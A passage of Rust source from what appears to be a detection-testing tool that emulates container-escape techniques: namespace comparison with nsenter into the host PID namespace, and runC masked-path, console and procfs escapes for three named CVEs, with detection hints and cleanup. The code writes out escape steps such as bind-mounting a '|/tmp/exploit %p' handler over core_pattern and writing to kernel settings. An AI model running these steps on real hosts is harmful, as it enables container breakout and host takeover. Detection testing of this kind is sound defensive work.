                default: Some("/tmp/signalbench_ns".to_string()),
            }],
            detection: "Monitor for: reading /proc/self/ns/*, reading /proc/1/ns/*, \
                namespace comparison operations, nsenter command execution, \
                setns syscalls."
                .to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec!["user".to_string()],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            let output_dir = config
                .parameters
                .get("output_dir")
                .cloned()
                .unwrap_or_else(|| "/tmp/signalbench_ns".to_string());

            debug!("[T1611-NS] Starting Namespace Escape Detection");

            let mut artefacts = Vec::new();
            let mut findings = Vec::new();
            let mut shared_namespaces = Vec::new();

            if dry_run {
                info!("[DRY RUN] Would perform Namespace Escape Detection:");
                info!("[DRY RUN] - Read /proc/self/ns/* for current namespaces");
                info!("[DRY RUN] - Read /proc/1/ns/* for init namespaces");
                info!("[DRY RUN] - Compare inode numbers to detect shared namespaces");
                info!("[DRY RUN] - Check for escape vectors via shared namespaces");

                return Ok(SimulationResult {
                    technique_id: self.info().id,
                    success: true,
                    message: "DRY RUN: Would perform namespace escape detection".to_string(),
                    artifacts: vec![output_dir],
                    cleanup_required: false,
                });
            }

            let output_dir = private_output_dir("[T1611-NS]", &output_dir)?;
            artefacts.push(output_dir.clone());

            // Detect container environment
            let container_env = detect_container_environment_with_prefix("T1611-NS");
            findings.push(format!(
                "[INFO] Container detected: {}",
                container_env.is_container
            ));
            findings.push(format!("[INFO] Runtime: {:?}", container_env.runtime));

            let namespaces = ["cgroup", "ipc", "mnt", "net", "pid", "user", "uts"];

            info!("[T1611-NS] Enumerating namespaces");

            // Read self namespaces
            let mut self_ns: std::collections::HashMap<String, u64> =
                std::collections::HashMap::new();
            let mut init_ns: std::collections::HashMap<String, u64> =
                std::collections::HashMap::new();

            for ns in &namespaces {
                let self_path = format!("/proc/self/ns/{}", ns);
                let init_path = format!("/proc/1/ns/{}", ns);

                debug!("[T1611-NS] Reading: {}", self_path);
                if let Ok(link) = fs::read_link(&self_path) {
                    let link_str = link.to_string_lossy();
                    // Extract inode from link like "pid:[4026531836]"
                    if let Some(start) = link_str.find('[') {
                        if let Some(end) = link_str.find(']') {
                            if let Ok(inode) = link_str[start + 1..end].parse::<u64>() {
                                self_ns.insert(ns.to_string(), inode);
                                debug!("[T1611-NS] self {} inode: {}", ns, inode);
                            }
                        }
                    }
                }

                debug!("[T1611-NS] Reading: {}", init_path);
                if let Ok(link) = fs::read_link(&init_path) {
                    let link_str = link.to_string_lossy();
                    if let Some(start) = link_str.find('[') {
                        if let Some(end) = link_str.find(']') {
                            if let Ok(inode) = link_str[start + 1..end].parse::<u64>() {
                                init_ns.insert(ns.to_string(), inode);
                                debug!("[T1611-NS] init {} inode: {}", ns, inode);
                            }
                        }
                    }
                }
            }

            // Compare namespaces
            info!("[T1611-NS] Comparing namespaces with init process");

            for ns in &namespaces {
                let self_inode = self_ns.get(*ns);
                let init_inode = init_ns.get(*ns);

                match (self_inode, init_inode) {
                    (Some(s), Some(i)) if s == i => {
                        shared_namespaces.push(ns.to_string());
                        let severity = match *ns {
                            "pid" => "[CRITICAL]",
                            "mnt" => "[CRITICAL]",
                            "net" => "[WARNING]",
                            _ => "[INFO]",
                        };
                        findings.push(format!(
                            "{} {} namespace SHARED with host (inode: {})",
                            severity, ns, s
                        ));
                        info!("[T1611-NS] {} namespace shared with host", ns);
                    }
                    (Some(s), Some(i)) => {
                        findings.push(format!(
                            "[SAFE] {} namespace isolated (self: {}, init: {})",
                            ns, s, i
                        ));
                    }
                    (Some(_), None) => {
                        findings.push(format!("[INFO] {} namespace: cannot read init ns", ns));
                    }
                    (None, _) => {
                        findings.push(format!("[INFO] {} namespace: cannot read self ns", ns));
                    }
                }
            }

            // Check for escape vectors based on shared namespaces
            if shared_namespaces.contains(&"pid".to_string()) {
                findings.push(
                    "[ESCAPE] PID namespace shared - can see/signal host processes!".to_string(),
                );

                // Try nsenter as proof of concept
                info!("[T1611-NS] Attempting nsenter to host PID namespace");
                let nsenter_output = Command::new("nsenter")
                    .env("PATH", OTHER_ROOT_PATH)
                    .args(["--target", "1", "--pid", "--", "ps", "aux"])
                    .output()
                    .await;

                if let Ok(output) = nsenter_output {
                    if output.status.success() {
                        findings
                            .push("[ESCAPE] nsenter to host PID namespace SUCCEEDED".to_string());
                        let ps_file = format!("{}/host_processes.txt", output_dir);
                        if let Ok(mut f) = private_file(&ps_file) {
                            let _ = f.write_all(output.stdout.as_slice());
                            artefacts.push(ps_file);
                        }
                    }
                }
            }

            if shared_namespaces.contains(&"mnt".to_string()) {
                findings.push(
                    "[ESCAPE] Mount namespace shared - full host filesystem access!".to_string(),
                );
            }

            if shared_namespaces.contains(&"net".to_string()) {
                findings.push(
                    "[WARNING] Network namespace shared - can access host network stack"
                        .to_string(),
                );
            }

            // Execute ls -la /proc/self/ns for telemetry
            info!("[T1611-NS] Executing: ls -la /proc/self/ns");
            let ls_output = Command::new("ls")
                .args(["-la", "/proc/self/ns"])
                .output()
                .await;

            if let Ok(output) = ls_output {
                if output.status.success() {
                    let ns_file = format!("{}/self_namespaces.txt", output_dir);
                    if let Ok(mut f) = private_file(&ns_file) {
                        let _ = f.write_all(output.stdout.as_slice());
                        artefacts.push(ns_file);
                    }
                }
            }

            // Write report
            let report_file = format!("{}/namespace_report.txt", output_dir);
            if let Ok(mut f) = private_file(&report_file) {
                let report = format!(
                    "SignalBench T1611-NS - Namespace Escape Detection Report\n{}\n\nShared Namespaces: {}\n{}\n\nFindings:\n{}\n",
                    "=".repeat(60),
                    shared_namespaces.len(),
                    if shared_namespaces.is_empty() { "None".to_string() } else { shared_namespaces.join(", ") },
                    findings.join("\n")
                );
                let _ = f.write_all(report.as_bytes());
                artefacts.push(report_file);
            }

            let escape_count = shared_namespaces
                .iter()
                .filter(|ns| *ns == "pid" || *ns == "mnt")
                .count();
            let message = if escape_count > 0 {
                format!(
                    "ESCAPE POSSIBLE: {} critical namespaces shared with host",
                    escape_count
                )
            } else if !shared_namespaces.is_empty() {
                format!(
                    "Partial isolation: {} namespaces shared",
                    shared_namespaces.len()
                )
            } else {
                "Full namespace isolation - no escape vectors via namespaces".to_string()
            };
            let message = host_qualified_verdict(
                detect_container_environment_with_prefix("T1611-NS").is_container,
                message,
            );

            info!("[T1611-NS] Technique complete: {}", message);

            Ok(SimulationResult {
                technique_id: self.info().id,
                success: true,
                message,
                artifacts: artefacts,
                cleanup_required: true,
            })
        })
    }

    fn cleanup<'a>(&'a self, artefacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move {
            debug!("[T1611-NS] Starting cleanup");

            remove_artifacts(artefacts)
                .map_err(|e| format!("[T1611-NS] Cleanup incomplete: {e}"))?;

            info!("[T1611-NS] Cleanup complete");
            Ok(())
        })
    }
}

// =============================================================================
// T1611.012: CVE-2025-31133 RunC Masked Path Escape
// =============================================================================

pub struct RunCMaskedPathEscape {}

#[async_trait]
impl AttackTechnique for RunCMaskedPathEscape {
    fn info(&self) -> Technique {
        Technique {
            id: "T1611.012".to_string(),
            name: "RunC Masked Path Escape".to_string(),
            description: "Container escape via CVE-2025-31133 runC masked path vulnerability. \
                Executes attack pattern by creating symlinks from /dev/null to target paths \
                like /proc/sys/kernel/core_pattern, attempting bind mount operations, probing \
                masked path accessibility, and attempting writes to exposed paths. When runC \
                improperly handles masked paths, an attacker can bypass path masking to access \
                sensitive host filesystem paths. Nothing takes effect, also with --force: the \
                settings are opened for writing but the values go to /dev/null, and the bind \
                mounts are made in a mount namespace of their own."
                .to_string(),
            category: "privilege_escalation".to_string(),
            parameters: vec![
                TechniqueParameter {
                    name: "output_dir".to_string(),
                    description: "Directory for output files".to_string(),
                    required: false,
                    default: Some("/tmp/signalbench_masked_path".to_string()),
                },
                TechniqueParameter {
                    name: "symlink_base".to_string(),
                    description: "Base directory for creating symlinks".to_string(),
                    required: false,
                    default: Some("/tmp/signalbench_symlinks".to_string()),
                },
            ],
            detection: "Monitor for: symlink creation targeting /dev/null, mount --bind \
                operations to /proc paths, access attempts to /proc/sys/kernel/core_pattern, \
                writes to masked paths, process spawning mount commands in containers."
                .to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec!["user".to_string()],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            let output_dir = config
                .parameters
                .get("output_dir")
                .cloned()
                .unwrap_or_else(|| "/tmp/signalbench_masked_path".to_string());

            let symlink_base = config
                .parameters
                .get("symlink_base")
                .cloned()
                .unwrap_or_else(|| "/tmp/signalbench_symlinks".to_string());

            let force_mode = config.force;

            debug!("[T1611.012] Starting RunC Masked Path Escape technique");
            debug!("[T1611.012] Output directory: {}", output_dir);
            debug!("[T1611.012] Symlink base: {}", symlink_base);
            debug!("[T1611.012] Force mode: {}", force_mode);

            let mut artefacts = Vec::new();
            let mut findings = Vec::new();
            let mut created_symlinks: Vec<String> = Vec::new();

            // Target paths for masked path exploitation
            let masked_targets = [
                "/proc/sys/kernel/core_pattern",
                "/proc/sys/kernel/modprobe",
                "/proc/sys/fs/binfmt_misc",
                "/proc/sysrq-trigger",
                "/proc/sys/kernel/panic",
            ];

            if dry_run {
                info!("[DRY RUN] Would perform RunC Masked Path Escape (CVE-2025-31133):");
                info!("[DRY RUN] - Create symlinks from /dev/null to target paths");
                info!("[DRY RUN] - Attempt bind mount operations");
                info!("[DRY RUN] - Probe masked path accessibility");
                info!("[DRY RUN] - Attempt writes to exposed paths");
                info!("[DRY RUN] - Output directory: {}", output_dir);

                return Ok(SimulationResult {
                    technique_id: self.info().id,
                    success: true,
                    message: "DRY RUN: Would perform RunC Masked Path Escape".to_string(),
                    artifacts: vec![output_dir],
                    cleanup_required: false,
                });
            }

            // Detect container environment
            let container_env = detect_container_environment_with_prefix("T1611.012");
            let caps = parse_capabilities_with_prefix("T1611.012");

            if !container_env.is_container && !force_mode {
                info!("[T1611.012] Not running in a container environment");
                findings.push(
                    "[INFO] Not detected as container - skipping (use force mode to override)"
                        .to_string(),
                );

                return Ok(SimulationResult {
                    technique_id: self.info().id,
                    success: true,
                    message: "[UNAVAILABLE] Not in a container environment - RunC escape not applicable (use --force to run anyway)".to_string(),
                    artifacts: vec![],
                    cleanup_required: false,
                });
            }

            if force_mode {
                info!("[T1611.012] [FORCE] Force mode enabled - bypassing container detection");
                findings.push("[FORCE] Force mode enabled - executing all operations".to_string());
            }

            findings.push(format!(
                "[INFO] Container detected: {}",
                container_env.is_container
            ));
            findings.push(format!("[INFO] Runtime: {:?}", container_env.runtime));
            findings.push(format!(
                "[INFO] CAP_SYS_ADMIN: {}",
                has_capability(&caps, CAP_SYS_ADMIN)
            ));

            let settings_before = kernel_settings();

            // Create output and symlink directories
            let (output_dir, symlink_base) =
                private_output_dirs("[T1611.012]", &output_dir, &symlink_base)?;
            artefacts.push(output_dir.clone());
            artefacts.push(symlink_base.clone());

            // =========================================================
            // Phase 1: Create symlinks from /dev/null to target paths
            // =========================================================
            info!("[T1611.012] Phase 1: Creating symlinks to masked paths");

            for (idx, target) in masked_targets.iter().enumerate() {
                let symlink_path = format!("{}/masked_target_{}", symlink_base, idx);

                debug!(
                    "[T1611.012] Creating symlink: {} -> {}",
                    symlink_path, target
                );

                // Remove existing symlink if present
                let _ = fs::remove_file(&symlink_path);

                // Create symlink
                match std::os::unix::fs::symlink(target, &symlink_path) {
                    Ok(_) => {
                        info!(
                            "[T1611.012] [OK] Created symlink: {} -> {}",
                            symlink_path, target
                        );
                        findings.push(format!(
                            "[EXEC] Symlink created: {} -> {}",
                            symlink_path, target
                        ));
                        created_symlinks.push(symlink_path.clone());
                        artefacts.push(symlink_path);
                    }
                    Err(e) => {
                        findings.push(format!(
                            "[ERROR] Failed to create symlink to {}: {}",
                            target, e
                        ));
                        debug!("[T1611.012] Symlink creation failed: {}", e);
                    }
                }
            }

            // =========================================================
            // Phase 2: Probe masked path accessibility
            // =========================================================
            info!("[T1611.012] Phase 2: Probing masked path accessibility");

            for target in &masked_targets {
                debug!("[T1611.012] Probing: {}", target);

                // Check if path is readable
                match fs::read_to_string(target) {
                    Ok(content) => {
                        let preview = content.chars().take(100).collect::<String>();
                        findings.push(format!(
                            "[EXEC] Path readable: {} (content: {}...)",
                            target, preview
                        ));
                        info!("[T1611.012] [OK] Readable: {}", target);
                    }
                    Err(e) => {
                        findings.push(format!("[INFO] Path not readable: {} - {}", target, e));
                    }
                }

                // Check if path exists via stat
                let stat_output = Command::new("stat").arg(target).output().await;

                if let Ok(output) = stat_output {
                    if output.status.success() {
                        findings.push(format!("[EXEC] stat succeeded: {}", target));
                    }
                }
            }

            // =========================================================
            // Phase 3: Attempt bind mount operations
            // =========================================================
            info!("[T1611.012] Phase 3: Attempting bind mount operations");

            let mount_test_dir = format!("{}/mount_test", output_dir);
            if let Err(e) = fs::create_dir(&mount_test_dir) {
                debug!("[T1611.012] Failed to create mount test dir: {}", e);
            }

            // /dev/null over a file of the run's, and a file of the run's over
            // core_pattern: real mounts, in a namespace that ends with them
            let bind_target = format!("{}/null_bind", mount_test_dir);
            let core_pattern_bind = format!("{}/core_pattern_test", mount_test_dir);
            let _ = write_private(&bind_target, b"placeholder");
            let _ = write_private(&core_pattern_bind, b"|/tmp/exploit %p");
            let mut mounts_made = 0;
            for (from, onto) in [
                ("/dev/null", bind_target.as_str()),
                (core_pattern_bind.as_str(), "/proc/sys/kernel/core_pattern"),
            ] {
                info!("[T1611.012] Executing: mount --bind {} {}", from, onto);
                match mount_in_own_namespace(&caps, &["--bind", from, onto]).await {
                    Ok(output) if output.status.success() => {
                        mounts_made += 1;
                        // over a file of the run's own it shows nothing
                        let shown = if onto.starts_with("/proc/") { "[OK]" } else { "[EXEC]" };
                        findings.push(format!(
                            "{shown} Bind mount succeeded: {from} -> {onto} (in a mount namespace of its own, gone again)"
                        ));
                        info!("[T1611.012] [OK] Bind mount succeeded");
                    }
                    Ok(output) => findings.push(format!(
                        "[INFO] Bind mount of {onto} blocked: {}",
                        String::from_utf8_lossy(&output.stderr).trim()
                    )),
                    Err(e) => findings.push(format!("[ERROR] mount command error: {}", e)),
                }
            }

            // =========================================================
            // Phase 4: Attempt writes to exposed paths
            // =========================================================
            info!("[T1611.012] Phase 4: Attempting writes to exposed paths");
            for (value, setting) in [
                ("|/tmp/test_handler %p", "/proc/sys/kernel/core_pattern"),
                ("/tmp/modprobe_test", "/proc/sys/kernel/modprobe"),
            ] {
                findings.push(attempt_setting_write("[T1611.012]", value, setting).await);
            }
            findings.push(settings_finding(&settings_before));

            // Read current core_pattern for enumeration
            if let Ok(content) = fs::read_to_string("/proc/sys/kernel/core_pattern") {
                findings.push(format!("[INFO] Current core_pattern: {}", content.trim()));
            }

            // Write report
            let report_file = format!("{}/masked_path_report.txt", output_dir);
            if let Ok(mut f) = private_file(&report_file) {
                let report = format!(
                    "SignalBench T1611.012 - RunC Masked Path Escape Report\n{}\n\nCVE: CVE-2025-31133\n\nSymlinks Created: {}\nMounts Made: {}\n\nFindings:\n{}\n",
                    "=".repeat(60),
                    created_symlinks.len(),
                    mounts_made,
                    findings.join("\n")
                );
                let _ = f.write_all(report.as_bytes());
                artefacts.push(report_file);
            }

            let message = runc_verdict("CVE-2025-31133", container_env.is_container, &findings, "Masked paths");

            let message = format!("{message} (kernel settings opened for writing, never written; mounts in a namespace of their own)");

            info!("[T1611.012] Technique complete: {}", message);

            Ok(SimulationResult {
                technique_id: self.info().id,
                success: true,
                message,
                artifacts: artefacts,
                cleanup_required: true,
            })
        })
    }

    fn cleanup<'a>(&'a self, artefacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move {
            debug!("[T1611.012] Starting cleanup");
            // The mounts and settings were only ever changed in namespaces that
            // are gone: what is left is the run's two directories.
            remove_artifacts(artefacts)
                .map_err(|e| format!("[T1611.012] Cleanup incomplete: {e}"))?;

            info!("[T1611.012] Cleanup complete");
            Ok(())
        })
    }
}

// =============================================================================
// T1611.013: CVE-2025-52565 RunC Console Escape
// =============================================================================

pub struct RunCConsoleEscape {}

#[async_trait]
impl AttackTechnique for RunCConsoleEscape {
    fn info(&self) -> Technique {
        Technique {
            id: "T1611.013".to_string(),
            name: "RunC Console Escape".to_string(),
            description:
                "Container escape via CVE-2025-52565 runC console handling vulnerability. \
                Executes attack pattern by creating symlinks from /dev/pts/* entries to targets, \
                attempting /dev/console bind operations, probing console access patterns, and \
                attempting pty manipulation. When runC improperly handles console devices, an \
                attacker can gain access to host terminal devices."
                    .to_string(),
            category: "privilege_escalation".to_string(),
            parameters: vec![
                TechniqueParameter {
                    name: "output_dir".to_string(),
                    description: "Directory for output files".to_string(),
                    required: false,
                    default: Some("/tmp/signalbench_console_escape".to_string()),
                },
                TechniqueParameter {
                    name: "symlink_base".to_string(),
                    description: "Base directory for creating symlinks".to_string(),
                    required: false,
                    default: Some("/tmp/signalbench_console_symlinks".to_string()),
                },
            ],
            detection: "Monitor for: symlink creation in /dev/pts, access to /dev/console, \
                mount operations on console devices, ioctl calls on pty devices, \
                unusual process access to /dev/tty*."
                .to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec!["user".to_string()],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            let output_dir = config
                .parameters
                .get("output_dir")
                .cloned()
                .unwrap_or_else(|| "/tmp/signalbench_console_escape".to_string());

            let symlink_base = config
                .parameters
                .get("symlink_base")
                .cloned()
                .unwrap_or_else(|| "/tmp/signalbench_console_symlinks".to_string());

            let force_mode = config.force;

            debug!("[T1611.013] Starting RunC Console Escape technique");
            debug!("[T1611.013] Output directory: {}", output_dir);
            debug!("[T1611.013] Force mode: {}", force_mode);

            let mut artefacts = Vec::new();
            let mut findings = Vec::new();
            let mut created_symlinks: Vec<String> = Vec::new();

            // Console and pty targets
            let console_targets = [
                "/dev/console",
                "/dev/tty",
                "/dev/tty0",
                "/dev/tty1",
                "/dev/ptmx",
            ];

            if dry_run {
                info!("[DRY RUN] Would perform RunC Console Escape (CVE-2025-52565):");
                info!("[DRY RUN] - Create symlinks from /dev/pts/* to targets");
                info!("[DRY RUN] - Attempt /dev/console bind operations");
                info!("[DRY RUN] - Probe console access patterns");
                info!("[DRY RUN] - Attempt pty manipulation");
                info!("[DRY RUN] - Output directory: {}", output_dir);

                return Ok(SimulationResult {
                    technique_id: self.info().id,
                    success: true,
                    message: "DRY RUN: Would perform RunC Console Escape".to_string(),
                    artifacts: vec![output_dir],
                    cleanup_required: false,
                });
            }

            // Detect container environment
            let container_env = detect_container_environment_with_prefix("T1611.013");
            let caps = parse_capabilities_with_prefix("T1611.013");

            if !container_env.is_container && !force_mode {
                info!("[T1611.013] Not running in a container environment");
                findings.push(
                    "[INFO] Not detected as container - skipping (use force mode to override)"
                        .to_string(),
                );

                return Ok(SimulationResult {
                    technique_id: self.info().id,
                    success: true,
                    message: "[UNAVAILABLE] Not in a container environment - RunC escape not applicable (use --force to run anyway)".to_string(),
                    artifacts: vec![],
                    cleanup_required: false,
                });
            }

            if force_mode {
                info!("[T1611.013] [FORCE] Force mode enabled - bypassing container detection");
                findings.push("[FORCE] Force mode enabled - executing all operations".to_string());
            }

            findings.push(format!(
                "[INFO] Container detected: {}",
                container_env.is_container
            ));
            findings.push(format!("[INFO] Runtime: {:?}", container_env.runtime));
            findings.push(format!(
                "[INFO] CAP_SYS_ADMIN: {}",
                has_capability(&caps, CAP_SYS_ADMIN)
            ));

            // Create directories
            let (output_dir, symlink_base) =
                private_output_dirs("[T1611.013]", &output_dir, &symlink_base)?;
            artefacts.push(output_dir.clone());
            artefacts.push(symlink_base.clone());

            // =========================================================
            // Phase 1: Enumerate /dev/pts entries
            // =========================================================
            info!("[T1611.013] Phase 1: Enumerating /dev/pts entries");

            let pts_entries: Vec<String> = match fs::read_dir("/dev/pts") {
                Ok(entries) => entries
                    .filter_map(|e| e.ok())
                    .filter_map(|e| e.path().to_str().map(|s| s.to_string()))
                    .collect(),
                Err(e) => {
                    findings.push(format!("[ERROR] Cannot read /dev/pts: {}", e));
                    Vec::new()
                }
            };

            findings.push(format!(
                "[INFO] Found {} /dev/pts entries",
                pts_entries.len()
            ));
            info!("[T1611.013] Found {} pts entries", pts_entries.len());

            // =========================================================
            // Phase 2: Create symlinks from /dev/pts entries to targets
            // =========================================================
            info!("[T1611.013] Phase 2: Creating symlinks to console targets");

            for (idx, target) in console_targets.iter().enumerate() {
                let symlink_path = format!("{}/console_target_{}", symlink_base, idx);

                debug!(
                    "[T1611.013] Creating symlink: {} -> {}",
                    symlink_path, target
                );

                let _ = fs::remove_file(&symlink_path);

                match std::os::unix::fs::symlink(target, &symlink_path) {
                    Ok(_) => {
                        info!(
                            "[T1611.013] [OK] Created symlink: {} -> {}",
                            symlink_path, target
                        );
                        findings.push(format!(
                            "[EXEC] Symlink created: {} -> {}",
                            symlink_path, target
                        ));
                        created_symlinks.push(symlink_path.clone());
                        artefacts.push(symlink_path);
                    }
                    Err(e) => {
                        findings.push(format!(
                            "[ERROR] Failed to create symlink to {}: {}",
                            target, e
                        ));
                    }
                }
            }

            // Create symlinks for pts entries
            for (idx, pts_entry) in pts_entries.iter().take(5).enumerate() {
                let symlink_path = format!("{}/pts_link_{}", symlink_base, idx);

                let _ = fs::remove_file(&symlink_path);

                match std::os::unix::fs::symlink(pts_entry, &symlink_path) {
                    Ok(_) => {
                        findings.push(format!(
                            "[EXEC] PTS symlink: {} -> {}",
                            symlink_path, pts_entry
                        ));
                        created_symlinks.push(symlink_path.clone());
                        artefacts.push(symlink_path);
                    }
                    Err(e) => {
                        findings.push(format!("[ERROR] PTS symlink failed: {}", e));
                    }
                }
            }

            // =========================================================
            // Phase 3: Probe console access patterns
            // =========================================================
            info!("[T1611.013] Phase 3: Probing console access patterns");

            for target in &console_targets {
                debug!("[T1611.013] Probing: {}", target);

                // Check accessibility
                let access_output = Command::new("test").args(["-r", target]).output().await;

                if let Ok(output) = access_output {
                    if output.status.success() {
                        findings.push(format!("[EXEC] {} is readable", target));
                        info!("[T1611.013] [OK] Readable: {}", target);
                    } else {
                        findings.push(format!("[INFO] {} not readable", target));
                    }
                }

                // Check write accessibility
                let write_access = Command::new("test").args(["-w", target]).output().await;

                if let Ok(output) = write_access {
                    if output.status.success() {
                        findings.push(format!("[EXEC] {} is writable", target));
                        info!("[T1611.013] [OK] Writable: {}", target);
                    }
                }

                // Stat the device
                let stat_output = Command::new("stat").arg(target).output().await;

                if let Ok(output) = stat_output {
                    if output.status.success() {
                        let stat_info = String::from_utf8_lossy(&output.stdout);
                        let first_line = stat_info.lines().next().unwrap_or("");
                        findings.push(format!("[INFO] stat {}: {}", target, first_line));
                    }
                }
            }

            // =========================================================
            // Phase 4: Attempt /dev/console bind operations
            // =========================================================
            info!("[T1611.013] Phase 4: Attempting console bind operations");

            let console_bind_target = format!("{}/console_bind", output_dir);

            // Create a character device placeholder (requires privileges)
            info!("[T1611.013] Executing: mknod {} c 5 1", console_bind_target);
            let mknod_output = Command::new("mknod")
                .args([&console_bind_target, "c", "5", "1"])
                .output()
                .await;

            match mknod_output {
                Ok(output) => {
                    if output.status.success() {
                        findings.push(format!("[EXEC] mknod succeeded: {}", console_bind_target));
                        artefacts.push(console_bind_target.clone());
                    } else {
                        findings
                            .push("[INFO] mknod blocked (expected without privileges)".to_string());

                        // Fall back to regular file for bind mount attempt
                        if let Ok(mut f) = private_file(&console_bind_target) {
                            let _ = f.write_all(b"placeholder");
                            artefacts.push(console_bind_target.clone());
                        }
                    }
                }
                Err(e) => {
                    findings.push(format!("[ERROR] mknod error: {}", e));
                }
            }

            // Attempt bind mount to console
            info!(
                "[T1611.013] Executing: mount --bind /dev/console {}",
                console_bind_target
            );
            let mut mounts_made = 0;
            match mount_in_own_namespace(&caps, &["--bind", "/dev/console", &console_bind_target]).await {
                Ok(output) => {
                    let stderr = String::from_utf8_lossy(&output.stderr);
                    if output.status.success() {
                        findings.push(
                            "[OK] Console bind mount SUCCEEDED - potential escape! (in a mount namespace of its own, gone again)".to_string(),
                        );
                        info!("[T1611.013] [OK] Console bind mount succeeded!");
                        mounts_made += 1;
                    } else {
                        findings.push(format!(
                            "[INFO] Console bind mount blocked: {}",
                            stderr.trim()
                        ));
                    }
                }
                Err(e) => {
                    findings.push(format!("[ERROR] mount command error: {}", e));
                }
            }

            // =========================================================
            // Phase 5: Attempt pty manipulation
            // =========================================================
            info!("[T1611.013] Phase 5: Attempting pty manipulation");

            // Try to open ptmx
            info!("[T1611.013] Probing /dev/ptmx access");
            let ptmx_output = Command::new("sh")
                .args(["-c", "exec 3>/dev/ptmx && echo success || echo failed"])
                .output()
                .await;

            match ptmx_output {
                Ok(output) => {
                    let stdout = String::from_utf8_lossy(&output.stdout);
                    if stdout.contains("success") {
                        findings.push("[EXEC] /dev/ptmx accessible - can allocate pty".to_string());
                    } else {
                        findings.push("[INFO] /dev/ptmx access restricted".to_string());
                    }
                }
                Err(e) => {
                    findings.push(format!("[ERROR] ptmx probe error: {}", e));
                }
            }

            // Check pts filesystem mount options
            info!("[T1611.013] Checking pts mount options");
            let mount_info = enumerate_mounts_with_prefix("T1611.013");
            for mount in &mount_info {
                if mount.target.contains("pts") {
                    findings.push(format!(
                        "[INFO] PTS mount: {} -> {} ({})",
                        mount.source, mount.target, mount.options
                    ));
                }
            }

            // Write report
            let report_file = format!("{}/console_escape_report.txt", output_dir);
            if let Ok(mut f) = private_file(&report_file) {
                let report = format!(
                    "SignalBench T1611.013 - RunC Console Escape Report\n{}\n\nCVE: CVE-2025-52565\n\nSymlinks Created: {}\nPTS Entries Found: {}\nMounts Made: {}\n\nFindings:\n{}\n",
                    "=".repeat(60),
                    created_symlinks.len(),
                    pts_entries.len(),
                    mounts_made,
                    findings.join("\n")
                );
                let _ = f.write_all(report.as_bytes());
                artefacts.push(report_file);
            }

            let message =
                runc_verdict("CVE-2025-52565", container_env.is_container, &findings, "Console devices");

            let message = format!("{message} (the bind mount in a mount namespace of its own)");

            info!("[T1611.013] Technique complete: {}", message);

            Ok(SimulationResult {
                technique_id: self.info().id,
                success: true,
                message,
                artifacts: artefacts,
                cleanup_required: true,
            })
        })
    }

    fn cleanup<'a>(&'a self, artefacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move {
            debug!("[T1611.013] Starting cleanup");
            // The mounts and settings were only ever changed in namespaces that
            // are gone: what is left is the run's two directories.
            remove_artifacts(artefacts)
                .map_err(|e| format!("[T1611.013] Cleanup incomplete: {e}"))?;

            info!("[T1611.013] Cleanup complete");
            Ok(())
        })
    }
}

// =============================================================================
// T1611.014: CVE-2025-52881 RunC Procfs Escape
// =============================================================================

pub struct RunCProcfsEscape {}

#[async_trait]
impl AttackTechnique for RunCProcfsEscape {
    fn info(&self) -> Technique {
        Technique {
            id: "T1611.014".to_string(),
            name: "RunC Procfs Escape".to_string(),
            description: "Container escape via CVE-2025-52881 runC procfs handling vulnerability. \
                Executes attack pattern by attempting shared mount manipulation (mount --make-shared), \
                creating symlinks targeting /proc paths (/proc/sys/kernel/*), probing procfs write \
                accessibility, and attempting writes to writable /proc entries. When runC improperly \
                handles procfs mounts, an attacker can manipulate host kernel parameters. Nothing \
                takes effect, also with --force: the propagation changes and the hostname write \
                happen in namespaces of their own, and core_pattern and panic are opened for \
                writing but the values go to /dev/null.".to_string(),
            category: "privilege_escalation".to_string(),
            parameters: vec![
                TechniqueParameter {
                    name: "output_dir".to_string(),
                    description: "Directory for output files".to_string(),
                    required: false,
                    default: Some("/tmp/signalbench_procfs_escape".to_string()),
                },
                TechniqueParameter {
                    name: "symlink_base".to_string(),
                    description: "Base directory for creating symlinks".to_string(),
                    required: false,
                    default: Some("/tmp/signalbench_procfs_symlinks".to_string()),
                },
            ],
            detection: "Monitor for: mount --make-shared operations, symlink creation to /proc paths, \
                writes to /proc/sys/kernel/*, access to sensitive procfs entries, \
                mount operations involving procfs.".to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec!["user".to_string()],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            let output_dir = config
                .parameters
                .get("output_dir")
                .cloned()
                .unwrap_or_else(|| "/tmp/signalbench_procfs_escape".to_string());

            let symlink_base = config
                .parameters
                .get("symlink_base")
                .cloned()
                .unwrap_or_else(|| "/tmp/signalbench_procfs_symlinks".to_string());

            let force_mode = config.force;

            debug!("[T1611.014] Starting RunC Procfs Escape technique");
            debug!("[T1611.014] Output directory: {}", output_dir);
            debug!("[T1611.014] Force mode: {}", force_mode);

            let mut artefacts = Vec::new();
            let mut findings = Vec::new();
            let mut created_symlinks: Vec<String> = Vec::new();

            // Procfs targets for manipulation
            let procfs_targets = [
                "/proc/sys/kernel/core_pattern",
                "/proc/sys/kernel/modprobe",
                "/proc/sys/kernel/hostname",
                "/proc/sys/kernel/domainname",
                "/proc/sys/kernel/shmmax",
                "/proc/sys/kernel/shmall",
                "/proc/sys/kernel/panic",
                "/proc/sys/kernel/panic_on_oops",
                "/proc/sys/fs/file-max",
                "/proc/sys/net/core/somaxconn",
            ];

            if dry_run {
                info!("[DRY RUN] Would perform RunC Procfs Escape (CVE-2025-52881):");
                info!("[DRY RUN] - Attempt shared mount manipulation (mount --make-shared)");
